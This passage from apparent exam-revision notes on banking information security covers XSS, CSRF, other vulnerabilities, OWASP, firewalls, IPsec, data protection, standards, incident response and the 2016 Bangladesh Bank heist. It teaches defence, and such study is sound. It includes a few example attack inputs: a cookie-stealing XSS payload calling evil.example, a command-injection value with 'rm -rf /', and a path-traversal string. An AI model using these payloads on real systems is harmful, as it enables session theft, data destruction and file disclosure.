The attacker injects **malicious JavaScript** into a web page that is then executed in **other users' browsers**, e.g. to steal session cookies or show fake login forms.

| Type | How |
|---|---|
| **Stored (persistent)** | Script saved on the server (comment, profile field) and served to every visitor: most dangerous |
| **Reflected (non-persistent)** | Script in a URL parameter is echoed back in the response; the victim must click a crafted link |
| **DOM-based** | Client-side JavaScript writes untrusted data into the page (`innerHTML`) |

Example input: `<script>fetch('https://evil.example/?c=' + document.cookie)</script>`

**Defences:** **context-aware output encoding/escaping** (`<` → `&lt;`), input validation, **Content Security Policy (CSP)** header, **HttpOnly** cookies (JavaScript cannot read them), safe framework templating, avoiding `innerHTML` with untrusted data.

### 9.3 Cross-Site Request Forgery (CSRF)

A malicious site tricks a **logged-in user's browser** into sending an unwanted request to a trusted site (the browser automatically attaches the user's cookies). Example: a hidden form on an attacker page submits `POST /transfer?to=attacker&amount=50000` to the bank.

**Defences:** **anti-CSRF tokens** (random, per session/form, checked by the server), **SameSite** cookie attribute (`Strict` or `Lax`), re-authentication or OTP for sensitive actions, checking `Origin`/`Referer` headers, never changing state with GET.

| Basis | XSS | CSRF |
|---|---|---|
| Exploits | The user's trust in a **website** | The website's trust in the user's **browser** |
| Attacker code runs | In the victim's browser, on the trusted site | No code runs on the trusted site; a forged request is sent |
| Needs the victim logged in? | No (but steals more if so) | **Yes** |
| Main fix | Output encoding, CSP | Anti-CSRF tokens, SameSite cookies |

### 9.4 Other vulnerabilities

| Vulnerability | Description | Fix |
|---|---|---|
| **Buffer overflow** | Writing more data than a buffer holds overwrites adjacent memory (return address) → crash or code execution. Classic in C (`gets`, `strcpy`) | Bounds checking, safe functions (`fgets`, `strncpy`), memory-safe languages, **stack canaries, ASLR, DEP/NX** |
| Integer overflow | Arithmetic wraps around (e.g. negative amounts become huge) | Range checks |
| **Command injection** | Input passed to an OS shell (`; rm -rf /`) | Avoid shell calls, allow-list input, parameterised APIs |
| LDAP / XML / NoSQL injection | Same idea in other interpreters | Parameterisation, escaping |
| **XXE** (XML External Entity) | XML parser fetches external entities → file disclosure, SSRF | Disable external entities |
| **IDOR** (Insecure Direct Object Reference) | Changing an ID (`/statement?acc=1002`) shows another customer's data | **Server-side authorisation** check on every object |
| **Path traversal** | `../../etc/passwd` in a file parameter | Canonicalise paths, allow-list file names |
| **SSRF** (Server-Side Request Forgery) | The server is tricked into requesting internal URLs (cloud metadata endpoints) | Allow-list destinations, network segmentation |
| Insecure deserialisation | Untrusted serialised objects execute code | Do not deserialise untrusted data; integrity checks |
| **Race condition** (TOCTOU) | Two simultaneous withdrawals both pass the balance check | Database transactions and locking |
| Clickjacking | Invisible frame tricks users into clicking | `X-Frame-Options` / CSP `frame-ancestors` |
| Open redirect | Site redirects to any URL in a parameter (used in phishing) | Allow-list redirect targets |
| Hard-coded credentials | Passwords/keys in source code | Secrets vault, environment configuration |
| Security misconfiguration | Default passwords, directory listing, verbose errors, open cloud buckets | Hardening baselines, configuration reviews |

### 9.5 OWASP Top 10 (2021)

**OWASP** (Open Worldwide Application Security Project) publishes the most critical web application security risks.

| # | Risk | Example |
|---|---|---|
| **A01** | **Broken Access Control** (moved to #1) | IDOR, missing authorisation, privilege escalation |
| A02 | **Cryptographic Failures** (formerly "Sensitive Data Exposure") | Plain HTTP, weak algorithms, unsalted hashes |
| A03 | **Injection** (now includes XSS) | SQLi, command injection, XSS |
| A04 | Insecure Design | Missing threat modelling, no rate limit on OTP attempts |
| A05 | Security Misconfiguration | Default credentials, verbose errors, XXE |
| A06 | Vulnerable and Outdated Components | Old libraries with known CVEs (Log4Shell, 2021) |
| A07 | Identification and Authentication Failures | Weak passwords allowed, no MFA, session fixation |
| A08 | Software and Data Integrity Failures | Unsigned updates, insecure CI/CD, insecure deserialisation |
| A09 | Security Logging and Monitoring Failures | Attacks not detected or logged |
| A10 | **Server-Side Request Forgery (SSRF)** | Server fetches attacker-chosen URLs |

### 9.6 Secure coding practices and secure SDLC

**Secure coding rules:**
- **Validate all input** on the server side (allow-list: type, length, format, range); never trust the client.
- **Encode output** for its context (HTML, JavaScript, URL, SQL).
- Use **parameterised queries**.
- Strong **authentication and session management**: regenerate the session ID at login, set timeouts, secure cookie flags.
- **Authorise every request** on the server (deny by default).
- **Do not hard-code secrets**; use a vault/HSM.
- **Handle errors safely:** generic messages to users, details only in logs.
- **Log security events** (logins, failures, privilege changes) without logging passwords, PINs or full card numbers.
- Use vetted cryptographic libraries; never invent your own cryptography.
- Keep dependencies updated (software composition analysis).

**Secure SDLC (shift left):** security requirements → **threat modelling** (e.g. **STRIDE**: Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege) → secure design review → secure coding → **SAST** (static code analysis, white-box) → **DAST** (dynamic testing of the running app, black-box) → penetration testing → secure deployment → monitoring. **DevSecOps** builds these checks into the CI/CD pipeline.

---

## 🟠 10. Network security

Networking details (ports, protocols, NAT, VLAN) are in `01_Networking_Notes`.

### 10.1 Firewalls

A **firewall** monitors and controls traffic between networks according to rules (allow/deny by IP address, port, protocol, application).

| Type | Works at | Description |
|---|---|---|
| **Packet-filtering** | Layer 3–4 | Checks each packet's header (IP, port, protocol) independently: **stateless**, fast, no context |
| **Stateful inspection** | Layer 3–4 | Tracks **connection state**; allows return traffic only for established connections |
| **Application-level gateway (proxy)** | Layer 7 | Acts as an intermediary; inspects application content (HTTP, FTP commands) |
| Circuit-level gateway | Layer 5 | Validates TCP handshakes/sessions (SOCKS) |
| **NGFW** (Next-Generation Firewall) | Layer 3–7 | Stateful firewall + **IPS** + application awareness + user identity + TLS inspection |
| **WAF** (Web Application Firewall) | Layer 7 (HTTP) | Protects web apps against SQLi, XSS etc. |
| Host-based firewall | On one computer | Windows Defender Firewall, iptables |

**Rule principle:** **default deny** (block everything, then allow only what is needed). Rules are processed **top to bottom**; the first match wins.

### 10.2 DMZ and network segmentation

```
   Internet -- [External FW] -- DMZ (web server, mail relay, DNS) -- [Internal FW] -- Internal LAN
                                                                                   (CBS, DB servers)
```

- A **DMZ (demilitarised zone)** is a separate network segment for **public-facing servers**; if one is compromised, the internal network is still protected by the second firewall.
- **Segmentation** (VLANs, firewalls between zones) limits how far an attacker can move (**lateral movement**). Critical systems such as the **SWIFT environment** must be in a separate, tightly restricted zone (this was a key lesson of 2016).
- **Micro-segmentation** applies policies per workload (Zero Trust networks).

### 10.3 IDS and IPS

| Basis | IDS (Intrusion Detection System) | IPS (Intrusion Prevention System) |
|---|---|---|
| Action | **Detects and alerts** | **Detects and blocks** |
| Placement | **Out of band** (copy of traffic via a SPAN port/tap) | **Inline** (traffic passes through it) |
| Effect of failure | Network unaffected | Can block traffic (fail-open or fail-closed) |
| Risk of false positives | Only alerts | Can block legitimate traffic |

- **NIDS/NIPS** watch the network; **HIDS/HIPS** watch a single host (file integrity, logs).
- **Detection methods:** **signature-based** (matches known attack patterns: accurate for known attacks, misses new ones) vs **anomaly/behaviour-based** (learns normal behaviour, flags deviations: can catch zero-days but gives more false positives).
- **False positive** = alarm on legitimate activity; **false negative** = a real attack missed (more dangerous).
- Examples: Snort, Suricata, Zeek.

### 10.4 VPN and IPsec

A **VPN (Virtual Private Network)** creates an **encrypted tunnel** over a public network.
- **Site-to-site VPN:** connects branch networks to head office (gateway to gateway).
- **Remote-access VPN:** connects individual users (laptop to gateway).
- Technologies: **IPsec** (Layer 3), **SSL/TLS VPN** (via browser or client), WireGuard, older PPTP (insecure) and L2TP (no encryption by itself; used with IPsec).

**IPsec components:**

| Component | Provides |
|---|---|
| **AH (Authentication Header)**, IP protocol 51 | **Integrity + authentication** of the whole packet (including the outer IP header); **no encryption**; breaks with NAT |
| **ESP (Encapsulating Security Payload)**, IP protocol 50 | **Encryption (confidentiality)** + integrity + authentication of the payload |
| **IKE (Internet Key Exchange)**, UDP 500 | Negotiates **Security Associations (SAs)** and keys (uses Diffie-Hellman) |

| Mode | Protects | Use |
|---|---|---|
| **Transport mode** | Only the **payload**; original IP header kept | Host-to-host |
| **Tunnel mode** | The **whole original packet**, wrapped in a new IP header | **Site-to-site** VPNs between gateways |

### 10.5 Other network-security controls

- **Proxy server:** intermediary for client requests (content filtering, caching, hides internal addresses). **Reverse proxy** sits in front of servers (load balancing, TLS termination, WAF).
- **Honeypot:** a **decoy** system that attracts attackers to detect and study them; a **honeynet** is a network of honeypots.
- **SIEM (Security Information and Event Management):** collects and **correlates logs** from many sources in real time and raises alerts (Splunk, QRadar, Microsoft Sentinel).
- **SOC (Security Operations Centre):** the team (often 24 × 7) that monitors, detects and responds to incidents using the SIEM. **SOAR** automates response playbooks.
- **NAC (Network Access Control) / 802.1X:** only authenticated, compliant devices can connect.
- **Email security:** **SPF** (lists servers allowed to send for a domain), **DKIM** (digitally signs emails), **DMARC** (policy for failures + reporting), secure email gateways, sandboxing of attachments.
- **Wireless security:** WPA2/WPA3 (WPA3 uses SAE), Enterprise mode with 802.1X/RADIUS; avoid WEP and WPS.
- **Jump server (bastion host):** hardened host through which administrators reach sensitive systems.

---

## 🟠 11. Data security

### 11.1 Data states and classification

| State | Meaning | Protection |
|---|---|---|
| **Data at rest** | Stored (disks, databases, backups, laptops) | Full-disk encryption (BitLocker), database **TDE**, file encryption, access control |
| **Data in transit (motion)** | Moving across networks | **TLS**, VPN/IPsec, SSH, SFTP |
| **Data in use** | Being processed in memory | Access control, **confidential computing** (secure enclaves), masking on screen |

**Data classification** (example for a bank): **Public** (published rates) → **Internal** (circulars to staff) → **Confidential** (customer data, account balances) → **Restricted / highly confidential** (PINs, cryptographic keys, SWIFT credentials). Controls become stricter at each level. **Data owner** decides the classification; **data custodian** (IT) implements the controls.

### 11.2 Data-protection techniques

| Technique | What it does | Reversible? | Example |
|---|---|---|---|
| **Encryption** | Makes data unreadable without the key | Yes, with the key | AES-encrypted database |
| **Hashing** | One-way fixed-length digest | No | Password hashes |
| **Tokenisation** | Replaces sensitive data with a **random token**; the real value is kept in a secure **token vault** | Only through the vault | Card number → token in Apple Pay/Google Pay, card-on-file |
| **Data masking** | Hides part of the data for display or testing | Static masking: no | `XXXX-XXXX-XXXX-1234`, masked NID in reports |
| **Anonymisation** | Removes identifying information permanently | No | Statistical datasets |
| **Pseudonymisation** | Replaces identifiers with pseudonyms; re-identification possible with extra data | Yes (with the mapping) | Customer ID instead of name in analytics |

📝 **Tokenisation vs encryption:** an encrypted value can be decrypted by **anyone with the key** and is mathematically derived from the data; a token has **no mathematical relationship** to the original and can only be mapped back through the vault. Tokenisation greatly reduces **PCI DSS scope**.

### 11.3 Key management and HSM

- **Key lifecycle:** generation → distribution → storage → use → rotation → backup/escrow → revocation → destruction.
- **HSM (Hardware Security Module):** a **tamper-resistant hardware device** that generates, stores and uses cryptographic keys so keys never leave it in plain form. Banks use HSMs for **PIN verification**, card issuance (EMV keys), payment message signing and CA root keys. Certified to **FIPS 140-2/140-3** levels.
- **KMS** (Key Management Service) in the cloud; **dual control and split knowledge** (no single person knows a whole master key: key components held by different custodians).
- **Key escrow:** a copy of the key held by a trusted third party for recovery.

### 11.4 DLP, backup and disposal

- **DLP (Data Loss/Leakage Prevention):** monitors and **blocks sensitive data leaving** the organisation through email, USB, web uploads, printing (detects patterns such as card numbers or NIDs).
- **Backup:** **3-2-1 rule** (3 copies, 2 different media, 1 off-site); keep **offline or immutable** copies against ransomware; **test restores** regularly. Backup types and RPO/RTO: `12_Cloud_Notes` §3.
- **Secure disposal:** overwriting/wiping (several passes for old magnetic disks), **degaussing** (magnetic media), **crypto-erase** (destroy the key), **physical destruction** (shredding, disintegration) for SSDs and highly sensitive media.
- **Data retention:** keep records only as long as law/policy requires (banks must keep transaction records for a minimum period set by law and regulation).
- **Privacy principles:** lawful purpose, data minimisation, consent, accuracy, storage limitation, security, accountability (e.g. EU **GDPR**, 2018).

### 11.5 PCI DSS

**PCI DSS (Payment Card Industry Data Security Standard)** is set by the **PCI Security Standards Council** (founded by Visa, Mastercard, Amex, Discover, JCB). It applies to **anyone who stores, processes or transmits card data**. It is an **industry standard, not a law**; current version **4.0** (2022). It has **12 requirements** under 6 goals, e.g. install firewalls, do not use vendor defaults, **protect stored cardholder data**, encrypt transmission over public networks, use anti-malware, restrict access by need to know, assign unique IDs, restrict physical access, log and monitor, test security regularly, maintain a security policy.\
📝 **Never store the CVV/CVC2, full magnetic-stripe data or PIN** after authorisation, even encrypted.

---

## 🟠 12. Security management, standards and incident response

### 12.1 Governance documents

| Document | Nature | Example |
|---|---|---|
| **Policy** | High-level, **mandatory** management statement of intent | Information Security Policy |
| **Standard** | Mandatory specific requirements | "All laptops use AES-256 full-disk encryption" |
| **Procedure** | Step-by-step instructions | How to create a user account |
| **Guideline** | **Recommended**, not mandatory | Tips for choosing passphrases |
| Baseline | Minimum security configuration | Server hardening checklist (CIS Benchmarks) |

**Acceptable Use Policy (AUP):** what users may and may not do with IT resources. **CISO** (Chief Information Security Officer) leads the security programme, ideally **independent of the IT operations head** (separation of duties).

### 12.2 Standards and frameworks

| Standard | Scope |
|---|---|
| **ISO/IEC 27001** | Requirements for an **ISMS** (Information Security Management System); organisations can be **certified**; Annex A lists 93 controls (2022 version) |
| ISO/IEC 27002 | Guidance for implementing the controls |
| ISO/IEC 27005 | Information security risk management |
| ISO 22301 | Business continuity management |
| **NIST Cybersecurity Framework (CSF) 2.0** (2024) | Six functions: **Govern, Identify, Protect, Detect, Respond, Recover** (Govern added in 2.0) |
| NIST SP 800-53 / 800-61 | Security controls catalogue / incident handling guide |
| **PCI DSS** | Card data (above) |
| **COBIT** (ISACA) | IT governance and management |
| ITIL | IT service management |
| CIS Controls | Prioritised list of 18 practical security controls |
| **SWIFT CSCF** | SWIFT Customer Security Controls Framework (mandatory and advisory controls with annual attestation) |
| GDPR | EU data-protection regulation |
| SOC 2 | Audit report on a service provider's controls |

**ISMS PDCA cycle:** **Plan** (establish) → **Do** (implement) → **Check** (monitor and review) → **Act** (improve).

### 12.3 Security testing

| Activity | Description |
|---|---|
| **Vulnerability assessment** | Scans systems to **identify and list** known weaknesses (Nessus, OpenVAS); broad, automated, no exploitation |
| **Penetration testing** | Authorised simulated attack that **tries to exploit** weaknesses to show real impact; deeper, manual |
| **Black-box** test | Tester has **no prior knowledge** (like an outside attacker) |
| **White-box** test | Tester has **full knowledge** (source code, network diagrams) |
| **Grey-box** test | Partial knowledge (a normal user account) |
| **Red team / blue team / purple team** | Attackers / defenders / both cooperating to improve detection |
| Bug bounty | Rewards outside researchers for reporting vulnerabilities |
| **Security audit** | Formal check of compliance with policies and standards |

**Penetration-test phases:** planning and scoping (written authorisation, rules of engagement) → **reconnaissance** (passive: OSINT; active: scanning with Nmap) → scanning and enumeration → **exploitation** (Metasploit) → post-exploitation/privilege escalation → **reporting** with remediation advice.

- **CVE** (Common Vulnerabilities and Exposures): a unique ID for each public vulnerability (e.g. CVE-2021-44228 = Log4Shell). **CVSS**: severity score **0.0–10.0** (9.0–10.0 critical). **CWE**: categories of weakness types.
- **Patch management:** inventory → assess → test → deploy → verify; critical patches applied quickly.

### 12.4 Incident response

**NIST incident-response life cycle (SP 800-61):**

```
   Preparation --> Detection & Analysis --> Containment, Eradication --> Post-Incident Activity
        ^                                   & Recovery                  (lessons learned)
        |                                                                       |
        +-----------------------------------------------------------------------+
```

1. **Preparation:** IR plan, team (CSIRT), tools, contacts, training, backups.
2. **Detection and analysis:** monitor alerts (SIEM, IDS, user reports), confirm the incident, assess scope and severity.
3. **Containment:** limit damage (isolate infected machines, disable compromised accounts, block IPs). Short-term then long-term containment.
4. **Eradication:** remove the cause (malware, attacker accounts), patch the vulnerability.
5. **Recovery:** restore systems from clean backups, monitor closely, return to normal.
6. **Post-incident activity (lessons learned):** report, root-cause analysis, improve controls.

SANS uses six steps: Preparation, Identification, Containment, Eradication, Recovery, Lessons learned.

- **Event** (any observable occurrence) vs **incident** (an event that harms or threatens CIA) vs **breach** (confirmed data disclosure).
- **Digital forensics:** preserve evidence and keep a **chain of custody**; follow the **order of volatility** (collect CPU registers/cache and RAM before disk, and disk before backups); work on **bit-for-bit copies** verified by hashes, never on the original.
- **Business continuity and disaster recovery** (BCP/DRP, RPO/RTO): `12_Cloud_Notes` §3.

### 12.5 Security awareness and HR controls

Background checks, signed NDAs and acceptable-use agreements, regular awareness training and phishing drills, timely **access revocation** when staff leave or change roles (joiner-mover-leaver process), periodic **user access reviews** (recertification), clean-desk and clear-screen policies.

---

## 🔴 13. Bangladesh and banking context

### 13.1 The Bangladesh Bank heist (February 2016)

- **What happened:** attackers compromised Bangladesh Bank's network and its **SWIFT** environment (SWIFT Alliance Access server), then on the night of **4–5 February 2016** sent **35 fraudulent SWIFT payment instructions** worth about **US$951 million** to the **Federal Reserve Bank of New York**, asking it to pay out from Bangladesh Bank's account.
- **Outcome:** most payments were blocked. **Five payments worth US$101 million** went through: **US$20 million** to Sri Lanka was stopped and recovered (a spelling mistake, "fandation", in the beneficiary name raised suspicion), but **US$81 million** reached accounts at **RCBC** (Rizal Commercial Banking Corporation) in the **Philippines** and was laundered largely through **casinos**. Only a small part has been recovered.
- **How:** custom malware let the attackers send messages with valid credentials and **altered the local SWIFT software and its printer output** to hide the transactions and confirmations from staff. The timing exploited weekends and holidays in Bangladesh (Friday), New York (Saturday–Sunday) and the Philippines (Chinese New Year, 8 February).
- **Attribution:** the **Lazarus Group**, linked to North Korea (the US Department of Justice charged a North Korean programmer in 2018).
- **Weaknesses highlighted:** poor network segmentation, no firewall around the SWIFT environment, weak monitoring, insufficient access control.
- **Response:** SWIFT launched the **Customer Security Programme (CSP)** in 2016 with the **Customer Security Controls Framework (CSCF)**: mandatory controls (secure the environment, restrict access, detect anomalous activity) and **annual self-attestation** by all SWIFT users. Banks also adopted payment-pattern controls and daily validation reports.

### 13.2 Bangladesh laws and institutions

| Item | Fact |
|---|---|
| **ICT Act 2006** (amended 2009, 2013) | Legal recognition of **electronic records and digital signatures**; established the **Controller of Certifying Authorities (CCA)**. Its controversial section 57 was repealed in 2018 |
| **Digital Security Act 2018** | Replaced section 57 of the ICT Act; widely criticised |
| **Cyber Security Act 2023** | Replaced the Digital Security Act 2018 |
| **Cyber Security Ordinance 2025** | Replaced the Cyber Security Act 2023 |
| **BGD e-GOV CIRT** | National Computer Incident Response Team, under the **Bangladesh Computer Council (BCC)** |
| Sectoral CIRTs | Including a financial-sector CIRT for banks |
| **Bangladesh Bank ICT Security Guideline** | Bangladesh Bank's guideline on ICT security for banks and financial institutions: ICT governance, risk management, access control, data centre and DR, business continuity, cyber-security controls, audit |
| **BFIU** | Bangladesh Financial Intelligence Unit (anti-money laundering; see `07_Fintech_Notes`) |
| Payment and Settlement Systems Act 2024 | Payment-system regulation (see `07_Fintech_Notes`) |

⚠️ Laws in this area changed several times recently: check the current position on official sites before the exam.

### 13.3 Typical bank security controls

- **Maker-checker** (dual authorisation) for payments and master-data changes.
- **Segregation** of production, test and development environments; no real customer data in testing (use masking).
- **Privileged access management** with session recording for DBAs and system admins.
- **Two-factor authentication** for internet banking, OTP for transactions, **transaction limits** and alerts (SMS/email for every transaction).
- **Fraud monitoring** (velocity checks, unusual locations/devices, after-hours activity).
- **Daily reconciliation** of SWIFT, RTGS and nostro accounts.
- Card security: **EMV chip**, PIN in an HSM, **3-D Secure** for online card payments, **PCI DSS** compliance.
- **Regular VA/PT** (vulnerability assessment and penetration testing), IS audit, DR drills, staff awareness.
- **24 × 7 SOC** and incident reporting to Bangladesh Bank.

---

## ⚠️ 14. Exam traps and quick revision

### Exam traps

1. A **worm** spreads by itself; a **virus** needs a host and user action; a **Trojan** does not replicate.
2. To **sign**, use the **sender's private key**; to **encrypt for secrecy**, use the **receiver's public key**.
3. A digital signature gives authentication, integrity and **non-repudiation**, but **not confidentiality**.
4. A **MAC/HMAC** gives integrity and authentication but **not non-repudiation** (shared key).
5. **Hashing is not encryption**: no key, not reversible.
6. **Salt** defeats rainbow tables; it does not need to be secret.
7. **IDS detects**; **IPS prevents** (inline).
8. **Diffie-Hellman exchanges keys**; it does not encrypt and is open to MITM without authentication.
9. AES: block **128 bits**; keys 128/192/256 → **10/12/14 rounds**. DES: **56-bit** key, 64-bit block, 16 rounds.
10. **ECB** leaks patterns; **GCM** gives encryption **and** integrity.
11. Keys for n users: symmetric n(n − 1)/2, asymmetric 2n.
12. MD5 = 128 bits, SHA-1 = 160 bits (both broken), SHA-256 = 256 bits.
13. Password + security question = **one** factor; card + PIN = two factors.
14. **FAR** = impostor accepted (security risk); **FRR** = genuine user rejected; lower **CER** = better.
15. Bell-LaPadula = **no read up, no write down** (confidentiality); Biba = **no read down, no write up** (integrity).
16. **AH** gives integrity/authentication without encryption; **ESP** encrypts. **Tunnel mode** protects the whole packet.
17. **Pharming** uses DNS poisoning; **phishing** uses deceptive messages; **vishing** = voice; **smishing** = SMS; **whaling** = executives.
18. OWASP 2021 #1 = **Broken Access Control**; XSS is now part of **Injection** (A03).
19. The primary fix for SQL injection is **parameterised queries**, not input filtering alone.
20. 2016 heist: **35** messages, ~**US$951 million** requested, **US$81 million** lost to the **Philippines** (RCBC), **Lazarus Group**, led to **SWIFT CSP**.

### Quick revision table

| Topic | Remember |
|---|---|
| CIA | Confidentiality (encryption) · Integrity (hashing, signatures) · Availability (backups, redundancy) |
| AAA | Authentication → Authorisation → Accounting |
| Factors | Know · Have · Are (MFA = different categories) |
| Access models | DAC (owner) · MAC (labels) · RBAC (roles) · ABAC (attributes) |
| Symmetric | DES (56-bit) · 3DES · **AES** (128-bit block) · RC4 (broken) |
| Asymmetric | **RSA** (factoring) · **DH** (discrete log, key exchange) · **ECC** (short keys) |
| RSA | n = pq · φ = (p − 1)(q − 1) · ed ≡ 1 mod φ · C = Mᵉ mod n · M = Cᵈ mod n |
| Hash sizes | MD5 128 · SHA-1 160 · SHA-256 256 · SHA-512 512 |
| PKI | CA issues · RA verifies · X.509 certificate · CRL/OCSP revocation |
| TLS | Asymmetric handshake → symmetric session key; use TLS 1.2/1.3 |
| Web attacks | SQLi → prepared statements · XSS → output encoding/CSP · CSRF → tokens/SameSite |
| Firewalls | Packet filter (stateless) · Stateful · Proxy (L7) · NGFW · WAF |
| IPsec | AH (51, no encryption) · ESP (50, encryption) · IKE (UDP 500) |
| Data protection | Encryption (reversible with key) · Tokenisation (vault) · Masking · Hashing (one-way) |
| Standards | ISO 27001 (ISMS) · PCI DSS (cards) · NIST CSF 2.0 (Govern, Identify, Protect, Detect, Respond, Recover) |
| Incident response | Preparation → Detection & Analysis → Containment, Eradication & Recovery → Lessons learned |
| Risk | ALE = SLE × ARO · treat by avoid, mitigate, transfer, accept |
